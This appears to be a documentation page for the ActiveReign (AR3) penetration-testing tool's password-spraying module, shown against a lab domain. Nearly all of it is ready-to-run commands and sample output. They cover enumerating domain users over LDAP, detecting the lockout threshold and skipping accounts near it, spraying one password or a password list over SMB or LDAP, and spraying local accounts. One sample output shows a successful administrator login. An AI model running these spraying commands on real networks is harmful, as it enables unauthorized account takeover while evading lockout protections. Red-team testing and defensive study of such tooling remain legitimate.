### Domain Password Spraying with LDAP to Extract Users
ActiveReign can simplify the process of password spraying on a domain. If you already have credentials, LDAP can be used to enumerate users, detect the lockout threshold, and compare to preventing lockouts. <br>
*Note: this method requires a pair of credentials in the database*

```
activereign spray --domain-users -p 'Password123' -d demo.local -id 1 dc01.demo.local
```
Example Output:
```
[*] LDAP Authentication         demo.local\user00 (Password: P*******) (Hash: False])
[+] Domain lockout threshold detected: 5	 Logon_Server: 192.168.1.24
[+] Removed User: administrator (Query User)
[+] Removed User: user01 (BadPwd: 5)
[+] Removed User: User02 (BadPwd: 4)
[+] 15/17 users collected
[*] Performing Password Spray @ 10-07-2019 13:52:41 [Users: 15] [Password: Password123] [Method: SMB]
[+] DC01.demo.local             192.168.1.24    SMB              demo.local\Administrator        Password123  Adm!n
```


### Traditional Password Spray
* Single Password
```
activereign spray -U users.txt -p Summer2019 -d demo.local dc01.demo.local
```
* Password File
```
activereign spray -U users.txt -P passwords.txt -d demo.local dc01.demo.local
```
### Spray Methods
By Default AR3 will use ```SMB``` to perform password spraying. However, when targeting a domain, users can perform password spraying attacks over ```LDAP``` as well.

```
activereign spray -U users.txt -p Summer2019 -d demo.local -m ldap --ldap-srv dc01.demo.local dc01.demo.local
```

### Local Password Spray
*Local authentication only supports the ```smb``` method*
```
activereign spray -U users.txt -p Summer2019 --local-auth 192.168.1.7
```